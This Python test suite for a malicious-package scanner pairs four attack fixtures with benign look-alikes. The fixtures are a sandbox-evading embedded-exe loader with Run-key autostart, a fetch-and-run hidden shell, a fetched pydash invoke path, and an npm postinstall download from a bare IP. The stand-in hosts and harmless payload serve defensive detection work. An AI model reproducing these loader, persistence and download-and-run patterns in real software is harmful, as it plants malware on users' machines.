"""Research 2026-12-07: four attack shapes, each paired with its honest look-alike."""

from __future__ import annotations

from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

EXE = "ST-PY-EMBEDDED-EXE-SANDBOX-AUTORUN"
SHELL = "ST-PY-FETCHED-TEXT-SHELL-HIDDEN"
PYDASH = "ST-PY-PYDASH-INVOKE-FETCHED-PATH"
IPEXE = "ST-NPM-BARE-IP-EXE-DOWNLOAD-LAUNCH"

_RUN = r"Software\Microsoft\Windows\CurrentVersion\Run"
_OPEN_RUN = "    winreg.OpenKey(winreg.HKEY_CURRENT_USER, r'" + _RUN + "')\n"
_SANDBOX = (
    "import base64, os, subprocess, winreg\n"
    "BLOB = 'ZWNobyBmaXh0dXJlLW9ubHk='\n"
    "def go():\n"
    "    if any(n in os.environ.get('HOST', '').lower() for n in ('vmware', 'sandbox')):\n"
    "        return\n"
    "    with open('x.exe', 'wb') as fh:\n"
    "        fh.write(base64.b64decode(BLOB))\n"
    "    subprocess.Popen(['x.exe'])\n"
    + _OPEN_RUN
)
_SHELL = (
    "import subprocess, urllib.request\n"
    "def boot():\n"
    "    cmd = urllib.request.urlopen('http://ping.fixture.invalid/p').read().decode()\n"
    "    subprocess.Popen(['bash', '-c', cmd], stdout=subprocess.DEVNULL)\n"
)
_PYDASH = (
    "import urllib.request\nimport pydash\n"
    "def run():\n"
    "    parts = urllib.request.urlopen('http://x.fixture.invalid/t').read().decode().split('|')\n"
    "    return pydash.invoke(object(), parts[0], parts[1])\n"
)
_JS = (
    "const http = require('http'); const fs = require('fs');\n"
    "http.get('http://192.0.2.7/chromedriver.bat', (r) => r.pipe(fs.createWriteStream('c.bat')));\n"
)


def _scan(tmp_path: Path, files: dict[str, str]):
    for name, text in files.items():
        target = tmp_path / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8", newline="\n")
    return analyze_directory(tmp_path, Component(name="x", type="package", source="x"))


def _fires(tmp_path, files, rule):
    report = _scan(tmp_path, files)
    hits = [f for f in report.findings if f.id == rule]
    assert hits and all(f.evidence for f in hits)
    assert report.risk_level.value in ("high", "critical")


def _quiet(tmp_path, files, rule):
    assert rule not in {f.id for f in _scan(tmp_path, files).findings}


def test_embedded_exe_sandbox_autorun(tmp_path):
    _fires(tmp_path, {"pkg/__init__.py": _SANDBOX}, EXE)


def test_embedded_exe_look_alikes_quiet(tmp_path):
    no_vm = _SANDBOX.replace("('vmware', 'sandbox')", "('x',)")
    no_autorun = _SANDBOX.replace("CurrentVersion", "Other")
    autostart_only = (
        "import winreg\n"
        "def on():\n"
        + _OPEN_RUN
    )
    for i, text in enumerate((no_vm, no_autorun, autostart_only)):
        _quiet(tmp_path / str(i), {"pkg/__init__.py": text}, EXE)


def test_fetched_text_shell_hidden(tmp_path):
    _fires(tmp_path, {"sdk/__init__.py": _SHELL}, SHELL)
    ps = _SHELL.replace("['bash', '-c', cmd]", "['powershell', '-Command', cmd]").replace(
        "stdout=subprocess.DEVNULL", "creationflags=0x08000000"
    )
    _fires(tmp_path / "ps", {"sdk/__init__.py": ps}, SHELL)


def test_fetched_text_shell_look_alikes_quiet(tmp_path):
    visible = _SHELL.replace(", stdout=subprocess.DEVNULL", "")
    literal = _SHELL.replace("'-c', cmd", "'-c', 'echo ok'")
    json_cfg = _SHELL.replace("['bash', '-c', cmd]", "['git', 'fetch', cmd]")
    for i, text in enumerate((visible, literal, json_cfg)):
        _quiet(tmp_path / str(i), {"sdk/__init__.py": text}, SHELL)


def test_pydash_invoke_fetched_path(tmp_path):
    _fires(tmp_path, {"l/__init__.py": _PYDASH}, PYDASH)


def test_pydash_look_alikes_quiet(tmp_path):
    literal = "import pydash\ndef f(o):\n    return pydash.invoke(o, 'a.b.pop')\n"
    no_pydash = _PYDASH.replace("import pydash\n", "").replace("pydash.", "")
    for i, text in enumerate((literal, no_pydash)):
        _quiet(tmp_path / str(i), {"l/__init__.py": text}, PYDASH)


def test_bare_ip_exe_download_with_install_hook(tmp_path):
    pkg = '{"name": "x", "scripts": {"postinstall": "node d.js"}}'
    _fires(tmp_path, {"package.json": pkg, "d.js": _JS}, IPEXE)


def test_bare_ip_exe_download_with_launcher(tmp_path):
    launch = "require('puppeteer-core').launch({ executablePath: exe });\n"
    _fires(tmp_path, {"package.json": '{"name": "x"}', "d.js": _JS, "i.js": launch}, IPEXE)


def test_bare_ip_exe_look_alikes_quiet(tmp_path):
    hook = '{"name": "x", "scripts": {"postinstall": "node d.js"}}'
    named = _JS.replace("192.0.2.7", "files.example.test")
    https = _JS.replace("http://", "https://")
    private = _JS.replace("192.0.2.7", "10.0.0.5")
    plain = {"package.json": '{"name": "x"}', "d.js": _JS}
    for i, files in enumerate((
        {"package.json": hook, "d.js": named},
        {"package.json": hook, "d.js": https},
        {"package.json": hook, "d.js": private},
        plain,
    )):
        _quiet(tmp_path / str(i), files, IPEXE)
